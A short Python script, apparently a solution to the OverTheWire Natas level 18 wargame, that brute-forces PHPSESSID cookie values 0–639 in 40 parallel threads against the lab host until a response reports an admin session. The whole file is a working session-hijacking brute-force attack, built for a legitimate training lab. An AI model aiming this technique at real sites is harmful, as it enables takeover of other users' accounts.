import requests
from concurrent.futures import ThreadPoolExecutor

URL = "http://natas18.natas.labs.overthewire.org"
AUTH = ("natas18", "<password>")

MAX_ID = 640

def render(id):
    print(f"Attempting login with session id: '{id}'\033[K", end='\r', flush=True)

def try_login(id):
    render(id)
    data={"username": "natas19", "<password>": ""}
    cookies={"PHPSESSID": str(id)}
    response = requests.post(url=URL, auth=AUTH, data=data, cookies=cookies)
    if "You are an admin" in response.text:
        return id, response.text


def brute_force():
    with ThreadPoolExecutor(max_workers=40) as exc:
        for result in exc.map(try_login, range(0, MAX_ID)):
            if result:
                id, text = result
                print(f"Admin session found: '{id}'\033[K")
                print(text)
                break

brute_force()


